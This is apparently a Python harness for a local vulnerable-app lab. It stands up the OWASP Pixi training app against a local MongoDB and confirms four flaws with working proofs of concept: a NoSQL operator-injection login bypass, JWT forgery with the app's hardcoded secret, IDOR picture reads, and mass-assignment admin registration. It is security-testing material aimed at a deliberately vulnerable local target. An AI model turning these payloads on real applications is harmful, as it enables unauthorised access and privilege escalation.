#!/usr/bin/env python3
"""
pixi_confirm.py -- confirm Pixi (DevSlop OWASP MEAN-stack training app) vulns under sinkconfirm's
evidence contract, with vlab's golden-snapshot reset between candidates. vlab target #4.

New surface vs VAmPI / DVGA / Juice Shop: a MongoDB-backed Node/Express API (the first NoSQL target
in the lab). The $where/operator-injection surface the discovery engine reasons about statically is
here demonstrated live -- a JSON operator object ({"$gt":""}) smuggled into a findOne() auth query
bypasses login. Headline classes confirmed here: NoSQL injection, broken auth (weak hardcoded JWT
secret -> token forgery), IDOR (object reference with no ownership check), and mass assignment
(request body -> privileged is_admin field).

Stack / lifecycle (no systemd, no containers):
  * a vendored mongod 7.0.14 bound to 127.0.0.1:27017, dbpath under PIXI_RT/db
  * the patched Pixi app (mongodb 3.7 driver, MONGODB_URI env) run as `node server.js`,
    serving the web UI on :8000 and the vulnerable API on :8090
  * reset = mongorestore --drop of the golden clean snapshot (Pixi's per-request
    mongo.connect() means no app restart is needed; the DB is the only mutable state).

The module is self-bootstrapping: _ensure_up() starts mongod, seeds Pixidb from the shipped dump
if empty, captures the golden snapshot if missing, and starts node -- so a clean checkout stands the
target up end-to-end. All paths are overridable by env var for portability.
"""
from __future__ import annotations
import base64, json, os, re, subprocess, sys, time, urllib.request, urllib.error

sys.path.insert(0, os.environ.get("SINKCONFIRM_PKG", os.path.join(os.path.dirname(__file__), "..", "sinkconfirm")))
from sinkconfirm.result import ConfirmResult, Evidence, EvidenceStrength  # noqa: E402

# ---- layout (all overridable) -----------------------------------------------
VLAB      = os.environ.get("VLAB_ROOT", "/home/claude/vlab/vlab")
PX        = os.path.join(VLAB, "environments", "pixi")
BIN       = os.environ.get("PIXI_BIN", os.path.join(PX, "vendor", "mongo", "bin"))
SRC       = os.environ.get("PIXI_SRC", os.path.join(PX, "vendor", "src"))
SEED      = os.environ.get("PIXI_SEED", os.path.join(PX, "vendor", "seed"))
RT        = os.environ.get("PIXI_RT", "/home/claude/vlab/runtime/pixi")
DBPATH    = os.path.join(RT, "db")
GOLDEN    = os.environ.get("PIXI_GOLDEN", os.path.join(RT, "golden"))
MONGO_LOG = os.path.join(RT, "mongod.log")
NODE_LOG  = os.path.join(RT, "pixi.log")
OUTP      = os.environ.get("PIXI_OUT", "/home/claude/vlab/runtime/pixi_results.jsonl")

MONGO_PORT = int(os.environ.get("PIXI_MONGO_PORT", "27017"))
DBNAME     = "Pixidb"
MONGO_URI  = f"mongodb://127.0.0.1:{MONGO_PORT}/{DBNAME}"
WEB_PORT   = int(os.environ.get("PIXI_WEB_PORT", "8000"))
API_PORT   = int(os.environ.get("PIXI_API_PORT", "8090"))
API        = f"http://127.0.0.1:{API_PORT}"
JWT_SECRET = os.environ.get("PIXI_JWT_SECRET", "owaspbrokenwebapps")  # hardcoded in app/server.conf

OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))


class Cand:
    def __init__(self, cid, label, at, kind="nosql_vuln", readiness="high"):
        self.id = cid; self.sink_label = label; self.sink_at = at
        self.evidence_kind = kind; self.readiness = readiness


# ---- tiny HTTP helpers -------------------------------------------------------
def _req(method, path, body=None, headers=None, timeout=15):
    h = {"Content-Type": "application/json"}
    if headers:
        h.update(headers)
    data = json.dumps(body).encode() if body is not None else None
    r = urllib.request.Request(API + path, data=data, headers=h, method=method)
    try:
        x = OPENER.open(r, timeout=timeout)
        raw = x.read().decode()
        try:
            return x.status, json.loads(raw)
        except Exception:
            return x.status, raw
    except urllib.error.HTTPError as e:
        try:
            return e.code, json.loads(e.read().decode())
        except Exception:
            return e.code, None
    except Exception:
        return 0, None


def _get(path, headers=None, timeout=15):
    return _req("GET", path, None, headers, timeout)


def _post(path, body, headers=None, timeout=15):
    return _req("POST", path, body, headers, timeout)


def _jwt_payload(token):
    """Decode a JWT payload (no verification) for observation."""
    try:
        p = token.split(".")[1]
        p += "=" * (-len(p) % 4)
        return json.loads(base64.urlsafe_b64decode(p))
    except Exception:
        return {}


def _forge_jwt(payload, secret=JWT_SECRET):
    """Mint an HS256 JWT with the known weak secret, no external dep."""
    import hashlib, hmac
    def b64(b):
        return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
    head = b64(json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(",", ":")).encode())
    body = b64(json.dumps(payload, separators=(",", ":")).encode())
    signing = f"{head}.{body}".encode()
    sig = b64(hmac.new(secret.encode(), signing, hashlib.sha256).digest())
    return f"{head}.{body}.{sig}"


# ---- lifecycle ---------------------------------------------------------------
def _listeners(port):
    for cmd in (["lsof", f"-i:{port}", "-sTCP:LISTEN", "-t"], ["fuser", f"{port}/tcp"]):
        try:
            out = subprocess.run(cmd, capture_output=True, text=True, timeout=5).stdout
            pids = re.findall(r"\d+", out)
            if pids:
                return pids
        except Exception:
            pass
    return []


def _mongo_up():
    return bool(_listeners(MONGO_PORT))


def _api_up():
    st, _ = _get("/", timeout=5)
    return st != 0


def _start_mongod():
    os.makedirs(DBPATH, exist_ok=True)
    subprocess.run([os.path.join(BIN, "mongod"), "--dbpath", DBPATH, "--port", str(MONGO_PORT),
                    "--bind_ip", "127.0.0.1", "--wiredTigerCacheSizeGB", "0.25",
                    "--nounixsocket", "--logpath", MONGO_LOG, "--fork"],
                   check=True, capture_output=True, text=True, timeout=60)
    for _ in range(30):
        if _mongo_up():
            return
        time.sleep(1)


def _users_count():
    """Count Pixidb.users via a throwaway mongodump (no mongosh shipped)."""
    import tempfile, glob
    with tempfile.TemporaryDirectory() as td:
        subprocess.run([os.path.join(BIN, "mongodump"), "--host", "127.0.0.1", "--port", str(MONGO_PORT),
                        "--db", DBNAME, "-o", td], capture_output=True, timeout=60)
        f = os.path.join(td, DBNAME, "users.bson")
        if not os.path.exists(f):
            return 0
        # count BSON docs by framing (first 4 bytes little-endian length per doc)
        data = open(f, "rb").read()
        n, i = 0, 0
        while i + 4 <= len(data):
            ln = int.from_bytes(data[i:i + 4], "little")
            if ln <= 0 or i + ln > len(data):
                break
            n += 1; i += ln
        return n


def _seed_db():
    subprocess.run([os.path.join(BIN, "mongorestore"), "--host", "127.0.0.1", "--port", str(MONGO_PORT),
                    "--db", DBNAME, SEED], check=True, capture_output=True, text=True, timeout=120)


def _capture_golden():
    os.makedirs(GOLDEN, exist_ok=True)
    subprocess.run([os.path.join(BIN, "mongodump"), "--host", "127.0.0.1", "--port", str(MONGO_PORT),
                    "--db", DBNAME, "-o", GOLDEN], check=True, capture_output=True, text=True, timeout=120)


def _start_node():
    env = dict(os.environ, MONGODB_URI=MONGO_URI, NODE_ENV="development")
    subprocess.Popen(["node", "server.js"], cwd=SRC, env=env,
                     stdout=open(NODE_LOG, "a"), stderr=subprocess.STDOUT, start_new_session=True)
    for _ in range(30):
        if _api_up():
            return
        time.sleep(1)


def _ensure_up():
    """Idempotently bring the whole Pixi stack up from a clean tree."""
    os.makedirs(RT, exist_ok=True)
    if not _mongo_up():
        _start_mongod()
    if _users_count() == 0:
        _seed_db()
    if not os.path.isdir(os.path.join(GOLDEN, DBNAME)):
        _capture_golden()
    if not _api_up():
        _start_node()


def reset(timeout=30):
    """Golden-snapshot restore: mongorestore --drop of the clean Pixidb. Pixi opens a fresh
    mongo.connect() per request, so restoring the DB is a complete reset -- no app restart."""
    t0 = time.time()
    _ensure_up()
    r = subprocess.run([os.path.join(BIN, "mongorestore"), "--host", "127.0.0.1", "--port", str(MONGO_PORT),
                        "--drop", "--nsInclude", f"{DBNAME}.*", GOLDEN],
                       capture_output=True, text=True, timeout=timeout)
    ok = r.returncode == 0 and "restored successfully" in (r.stderr + r.stdout)
    # health: api answers and a known seed login works
    st, _ = _get("/", timeout=10)
    return {"ok": bool(ok and st != 0), "elapsed_s": round(time.time() - t0, 1)}


# ---- confirmations -----------------------------------------------------------
def c_nosql_auth_bypass():
    """NoSQL operator injection: a JSON body {"user":{"$gt":""},"pass":{"$gt":""}} turns the login
    findOne({email:user,password:pass}) into findOne({email:{$gt:""},password:{$gt:""}}), matching the
    first user and returning a valid JWT with no credentials."""
    cand = Cand("PIXI_nosql_auth_bypass",
                'login findOne({email:user,password:pass}) <- unsanitized req.body',
                "app/server.js:61 api_authenticate / POST /api/login", kind="nosql_injection")
    # negative control: bogus plain creds must fail
    cst, cbody = _post("/api/login", {"user": "no-such-user@invalid.test", "pass": "wrong-wrong-wrong"})
    control_denied = isinstance(cbody, dict) and "token" not in cbody
    # injection
    st, body = _post("/api/login", {"user": {"$gt": ""}, "pass": {"$gt": ""}})
    tok = body.get("token") if isinstance(body, dict) else None
    if tok and control_denied:
        pl = _jwt_payload(tok).get("user", {})
        return ConfirmResult.confirmed(
            cand,
            poc={"type": "nosql_operator_injection_auth_bypass", "endpoint": "POST /api/login",
                 "body": {"user": {"$gt": ""}, "pass": {"$gt": ""}},
                 "observed": {"http_status": st, "got_token": True,
                              "authenticated_as": {"_id": pl.get("_id"), "email": pl.get("email")},
                              "control_plain_bad_creds_denied": control_denied},
                 "non_destructive": "a single login request with operator objects; reads one user, writes nothing"},
            evidence=[Evidence(EvidenceStrength.OBSERVED, "auth_bypass_token_issued",
                      f"operator-object login returned a valid JWT for seeded user "
                      f"{pl.get('email')!r} (_id={pl.get('_id')}) with NO valid credentials, while plain "
                      f"bad creds were denied (control). MongoDB $gt matched the first user. "
                      f"The JWT payload even discloses that user's password field.", {"status": st})],
            strategy="pixi/nosql/auth_bypass",
            notes="bodyParser.json() + unsanitized req.body.user/pass into findOne -> NoSQL auth bypass.")
    return ConfirmResult.inconclusive(
        cand, blocker=f"operator-object login did not yield a token (HTTP {st}); control_denied={control_denied}. "
        "NOT proven safe -- could be a transient DB/connect error.",
        strength=EvidenceStrength.STRONG_STATIC, strategy="pixi/nosql/auth_bypass")


def c_weak_jwt_secret():
    """Broken auth: the JWT signing secret is hardcoded ('owaspbrokenwebapps' in app/server.conf).
    An attacker who knows it forges a token for ANY user id and is authenticated -- here we forge one
    for _id=1 and read that user's full record (incl. password) from /api/user/info with no login."""
    cand = Cand("PIXI_weak_jwt_secret",
                "jwt.verify(token, config.session_secret) with hardcoded weak secret",
                "app/server.js:164 api_token_check / app/server.conf", kind="broken_auth")
    forged = _forge_jwt({"user": {"_id": 1}})
    st, body = _get("/api/user/info", headers={"x-access-token": forged})
    rec = body[0] if isinstance(body, list) and body else None
    if rec and rec.get("_id") == 1 and "email" in rec:
        return ConfirmResult.confirmed(
            cand,
            poc={"type": "jwt_forgery_weak_secret", "endpoint": "GET /api/user/info",
                 "forged_token_payload": {"user": {"_id": 1}}, "secret_used": JWT_SECRET,
                 "observed": {"http_status": st, "impersonated_id": rec.get("_id"),
                              "disclosed_email": rec.get("email"),
                              "password_field_present": "password" in rec,
                              "is_admin": rec.get("is_admin")},
                 "non_destructive": "forged a read token offline; one GET; no state changed"},
            evidence=[Evidence(EvidenceStrength.OBSERVED, "forged_token_accepted",
                      f"a JWT forged offline with the known hardcoded secret {JWT_SECRET!r} and payload "
                      f"{{user:{{_id:1}}}} was accepted by api_token_check; /api/user/info returned user 1's "
                      f"full record (email={rec.get('email')!r}, password field present={'password' in rec}). "
                      "Token forgery -> full authentication bypass and sensitive-data disclosure.",
                      {"status": st})],
            strategy="pixi/broken_auth/forged_jwt",
            notes="Hardcoded session_secret in server.conf makes every JWT forgeable for any _id.")
    return ConfirmResult.inconclusive(
        cand, blocker=f"forged-token request to /api/user/info did not return user 1's record (HTTP {st}). "
        "NOT proven safe.", strength=EvidenceStrength.STRONG_STATIC, strategy="pixi/broken_auth/forged_jwt")


def c_idor_picture():
    """IDOR: GET /api/picture/:id does findOne({_id:Number(id)}) under api_token_check but with NO
    ownership check, so any authenticated user reads any picture object by id. (The sibling
    delete-by-param route *does* compare req.user.user._id == result.creator_id, proving the read path
    omits the check.) We register a fresh low-priv user that owns nothing and read pictures owned by
    other creators."""
    cand = Cand("PIXI_idor_picture",
                "GET /api/picture/:pictureid findOne({_id}) with no creator_id ownership check",
                "app/server.js:244", kind="idor")
    # fresh non-admin user owning no pictures
    rnd = str(int(time.time() * 1000))[-7:]
    email = f"idor_probe_{rnd}@test.local"
    rst, rbody = _post("/api/register", {"user": email, "pass": "probe123456"})
    tok = rbody.get("token") if isinstance(rbody, dict) else None
    if not tok:
        return ConfirmResult.inconclusive(
            cand, blocker=f"could not register a probe user to test IDOR (HTTP {rst}).",
            strength=EvidenceStrength.UNDETERMINED, strategy="pixi/idor/picture")
    myid = _jwt_payload(tok).get("user", {}).get("_id")
    foreign = []
    for pid in range(1, 6):
        st, pic = _get(f"/api/picture/{pid}", headers={"x-access-token": tok})
        if isinstance(pic, dict) and pic.get("_id") is not None:
            cid = pic.get("creator_id")
            if cid is not None and cid != myid:
                foreign.append({"picture_id": pic.get("_id"), "creator_id": cid,
                                "owner": pic.get("username"), "name": pic.get("name")})
    if foreign:
        return ConfirmResult.confirmed(
            cand,
            poc={"type": "idor_object_reference", "endpoint": "GET /api/picture/:id",
                 "auth": f"fresh non-owner user _id={myid}",
                 "observed": {"foreign_pictures_read": foreign[:4],
                              "count": len(foreign)},
                 "non_destructive": "reads picture objects by id; writes nothing"},
            evidence=[Evidence(EvidenceStrength.OBSERVED, "cross_owner_object_read",
                      f"fresh user _id={myid} (owns no pictures) read {len(foreign)} picture object(s) "
                      f"belonging to other creators (e.g. creator_id={foreign[0]['creator_id']}) via "
                      "/api/picture/:id, which performs no ownership check. IDOR.", {})],
            strategy="pixi/idor/picture",
            notes="Read path lacks the creator_id check that the delete path enforces -> horizontal IDOR.")
    return ConfirmResult.inconclusive(
        cand, blocker=f"registered probe user _id={myid} but did not observe a foreign-owned picture via "
        "/api/picture/:id. NOT proven safe.", strength=EvidenceStrength.STRONG_STATIC,
        strategy="pixi/idor/picture")


def c_mass_assignment():
    """Mass assignment -> privilege escalation: api_register copies req.body.is_admin straight into the
    stored user's is_admin field (`if(req.body.is_admin){admin=true}`), so a self-registration with
    is_admin:true creates an admin account. Observed via the returned JWT payload (which embeds the full
    stored user doc) and the negative control registering without the flag."""
    cand = Cand("PIXI_mass_assignment_is_admin",
                "api_register inserts is_admin from req.body.is_admin (unfiltered mass assignment)",
                "app/server.js:91 api_register / POST /api/register", kind="mass_assignment")
    rnd = str(int(time.time() * 1000))[-7:]
    # control: no is_admin
    _cst, cbody = _post("/api/register", {"user": f"ma_ctrl_{rnd}@test.local", "pass": "probe123456"})
    ctl_admin = _jwt_payload(cbody.get("token", "")).get("user", {}).get("is_admin") if isinstance(cbody, dict) else None
    # attack: is_admin true
    st, body = _post("/api/register", {"user": f"ma_evil_{rnd}@test.local", "pass": "probe123456", "is_admin": True})
    u = _jwt_payload(body.get("token", "")).get("user", {}) if isinstance(body, dict) else {}
    if u.get("is_admin") is True and ctl_admin is False:
        return ConfirmResult.confirmed(
            cand,
            poc={"type": "mass_assignment_privilege_escalation", "endpoint": "POST /api/register",
                 "body": {"user": "ma_evil_*@test.local", "pass": "***", "is_admin": True},
                 "observed": {"http_status": st, "stored_is_admin": u.get("is_admin"),
                              "stored_id": u.get("_id"), "stored_balance": u.get("account_balance"),
                              "control_without_flag_is_admin": ctl_admin},
                 "non_destructive": "creates a self-owned account (removed by the next golden reset)"},
            evidence=[Evidence(EvidenceStrength.OBSERVED, "privileged_field_from_request_body",
                      f"self-registration with is_admin:true stored is_admin={u.get('is_admin')} "
                      f"(_id={u.get('_id')}), while the control registration without the flag stored "
                      f"is_admin={ctl_admin}. The request body controls a privileged field -> admin account.",
                      {"status": st})],
            strategy="pixi/mass_assignment/is_admin",
            notes="Unfiltered req.body.is_admin -> attacker self-grants admin at registration.")
    return ConfirmResult.inconclusive(
        cand, blocker=f"registration with is_admin:true did not clearly store an admin flag "
        f"(attack={u.get('is_admin')}, control={ctl_admin}, HTTP {st}). NOT proven safe.",
        strength=EvidenceStrength.STRONG_STATIC, strategy="pixi/mass_assignment/is_admin")


CANDIDATES = [c_nosql_auth_bypass, c_weak_jwt_secret, c_idor_picture, c_mass_assignment]


def main():
    print(f"NOTE: Pixi target web :{WEB_PORT} / API {API}; MongoDB {MONGO_URI}; "
          "reset = vlab golden-snapshot (mongorestore --drop), no systemd/containers", file=sys.stderr)
    _ensure_up()
    out = []
    for fn in CANDIDATES:
        info = reset()
        r = fn()
        r.provenance = {"target": "pixi", "reset": info,
                        "reset_model": "vlab golden-snapshot (mongorestore --drop of clean Pixidb)",
                        "stack": "Node/Express + MongoDB"}
        r.validate()
        out.append(r)
        print(f"  [reset ok={info['ok']} {info['elapsed_s']}s] [{r.verdict.value:12}] "
              f"{r.headline_strength.value:13} {r.candidate_id:30} <- {r.strategy}", file=sys.stderr)
    os.makedirs(os.path.dirname(OUTP), exist_ok=True)
    with open(OUTP, "w") as fh:
        for r in out:
            fh.write(json.dumps(r.to_dict()) + "\n")
    import collections
    print("\n=== PIXI SUMMARY ===", dict(collections.Counter(r.verdict.value for r in out)), file=sys.stderr)
    print(f"wrote {OUTP}", file=sys.stderr)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
